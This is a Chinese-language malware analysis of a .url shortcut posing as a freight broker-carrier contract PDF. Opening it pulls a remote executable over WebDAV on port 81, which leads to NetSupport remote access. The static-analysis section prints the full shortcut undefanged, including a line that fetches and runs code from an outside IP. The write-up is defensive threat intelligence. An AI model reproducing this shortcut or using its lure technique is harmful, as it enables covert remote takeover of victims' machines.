# [sample] Windows 2026-01 伪装货运经纪合同 `.url` 快捷方式借 WebDAV 自定义端口 `@81` 投递远程可执行载荷与 NetSupport 远控实样

* **攻击类型**：高危权限诱导 · 商业远程监控与管理（RMM）工具滥用（`.url` InternetShortcut 图标伪装 + 非标端口 `@81` WebDAV UNC 路径远程执行）
* **活跃时间与地区**：2026-01-28（MalwareBazaar 捕获） · 面向北美货运与物流承运商（Broker-Carrier）机构 · 原文未披露具体发案数、感染量或涉案金额
* **涉事软件与样本**：伪装文件名 `JGS_EXPRESS_INC_Broker_Carrier_Agreement.pdf.url`（223 字节，伪装为 `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe` `IconIndex=11` PDF 文档图标） · 关联远控家族 `NetSupport`（NetSupport Manager） · 远程 WebDAV UNC 投递路径 `file://\\195[.]123[.]240[.]159@81\files\agreement[.]exe` · SHA-256 `d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69` · 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/NetSupport-WebDAVPort81-URL_d06f795676ff_d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/NetSupport-WebDAVPort81-URL_d06f795676ffe5d9.url`（归档副本：`corpus/samples/unpacked/d06f795676ffe5d9/d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.url`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（货运经纪合同业务邮件/文件投递）

* **行为序列与强迫交互**：
  1. 攻击者面向北美货运与物流承运商（Broker-Carrier）业务场景投递名为 `JGS_EXPRESS_INC_Broker_Carrier_Agreement.pdf.url` 的 Windows Internet 快捷方式（223 字节）。
  2. 样本利用“货运代理协议（Broker-Carrier Agreement）”的日常商业合同语义降低收件人警惕，并将快捷方式图标显式指向本机 Microsoft Edge 浏览器的 PDF 图标资源（`IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`，`IconIndex=11`），配合文件名中的 `.pdf` 双重视觉欺骗，使文件在 Windows 资源管理器中呈现为待签署或待审阅的 PDF 合同文档。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段邮件正文或带外聊天具体话术；实样诱饵语义仅体现于伪装文件名与文档图标。

![阶段 1 实景（同行为序列系统/机制真实参照）：以技术协助或商业/业务文档核验为由引导受害者在 Windows 端配合交互的远程支持入口参照（画面实景：Windows Quick Assist 窗口标题 Get help，说明“Let someone you trust view your screen or take control of your PC”，含 Security code from assistant 标签、Enter code 输入框与灰色 Submit 按钮）](../../assets/samples/windows/ref_lab_win_remote_assist_step1_code.png)

#### 阶段 2：诱导点击与 WebDAV 自定义端口 `@81` 远程拉取

* **行为序列与强迫交互**：
  1. 受害者将带 Edge PDF 图标的 `JGS_EXPRESS_INC_Broker_Carrier_Agreement.pdf.url` 误认为合同文件并双击打开。
  2. Windows Shell 解析 `[InternetShortcut]` 中的 `URL=file://\\195[.]123[.]240[.]159@81\files\agreement[.]exe` 字段，调用系统 WebClient 服务将 `@81` 解析为非标准 TCP 81 端口的 WebDAV 远程共享路径，从而绕过企业边界防火墙对 TCP 445（SMB）端口的常规封堵。
  3. 系统从外部裸 IP `195[.]123[.]240[.]159:81` 的 `\files\` 共享目录直接挂载并拉起远程可执行程序 `agreement.exe`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：端内权限放行与商业 RMM 客户端部署

* **行为序列与强迫交互**：
  1. 远程可执行程序 `agreement.exe` 启动后，在商业 RMM 滥用攻击序列中进一步部署并配置 `NetSupport`（NetSupport Manager）远程控制客户端（注：快捷方式本体字节仅记录至拉起 `agreement.exe`，下游 `NetSupport` 安装载荷属关联情报与事件上下文归因）。
  2. 当安装程序或远程管理代理请求系统变更或管理员权限时，若其携带合法商业厂商数字签名（Verified publisher），Windows 11 安全桌面 UAC 将展示常规蓝色确认弹窗而非未知发布者黄色告警框，诱导用户点击「Yes」放行系统级安装与驻留。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 3 实景（同行为序列系统/机制真实参照）：Windows 11 安全桌面 User Account Control (UAC) 合法签名发布者确认弹窗参照，蓝色标题栏询问「Do you want to allow this app to make changes to your device?」，显示 Verified publisher 及 Yes / No 按钮](../../assets/samples/windows/ref_official_win11_uac_signed_consent.png)

#### 阶段 4：远程接管与持久化控制

* **行为序列与强迫交互**：
  1. 商业 RMM 代理在受害者终端完成安装与上线后，攻击者可通过远程控制端直接查看受害者桌面、传输业务文件并执行远程命令，实现针对货运/物流企业终端的持续控机与后续渗透。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 4 实景（同行为序列商业 RMM 远程运维接管控制台机制参照，非 NetSupport 专属面板）：SimpleHelp 远程支持技师控制台，左侧 Machines 设备树列出设备分组，中部显示会话详情与 Remote Support、Screen Sharing、File Transfer 等操作工具栏，底部为 CPU 55%、内存 89% 状态条](../../assets/samples/windows/official_rmm_simplehelp_ui.png)

---

### 真实样本静态逆向与代码对抗特征

* **完整 `.url` 快捷方式载荷字节内容**（实测总长 `223` 字节，纯文本 INI 结构）：

```ini
[{009862A0-0000-0000-C000-000000005986}]
Prop3=19,2
[InternetShortcut]
IconIndex=11
IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe
IDList=
URL=file://\\195.123.240.159@81\files\agreement.exe
HotKey=0
```

* **关键对抗手法与静态分析边界**：
  1. **WebDAV 非标端口 `@81` 绕过 SMB 封锁**：`URL=` 字段使用 `file://\\<IP>@81\files\agreement.exe`，利用 Windows WebClient 原生支持的 `@<port>` 语法将远程 UNC 访问重定向至 HTTP/WebDAV TCP 81 端口，规避多数企业网络针对 TCP 445 的出口拦截。
  2. **本地合法程序图标伪装**：`IconFile` 指向本机已安装的 `msedge.exe` 并指定 `IconIndex=11`（PDF 关联图标），搭配 `.pdf.url` 双扩展名在默认隐藏已知扩展名的 Windows 资源管理器中高度拟态为合同 PDF。
  3. **样本静态边界**：快捷方式本体仅暴露外部裸 IP WebDAV 路径及远端文件名 `agreement.exe`，未内嵌 PE 二进制；`NetSupport` 家族归属与货运合同具体上下文源自关联事件情报与 MalwareBazaar 家族标签。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无新增外部权威网页报告（本案基于 MalwareBazaar 实时捕获样本及站内关联事件档案 `[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控` 整理）
* **真实下载样本**：
  * 样本来源：`MalwareBazaar` 实时捕获样本（`2026-01-28`，家族标签 `NetSupport`）
  * 完整 SHA-256：`d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69`
  * 本地 `样本总库_All_Samples` 路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/NetSupport-WebDAVPort81-URL_d06f795676ff_d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/NetSupport-WebDAVPort81-URL_d06f795676ffe5d9.url`
  * 归档副本路径：`corpus/samples/unpacked/d06f795676ffe5d9/d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.url`、`corpus/samples/raw/d06f795676ffe5d9/d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.zip`
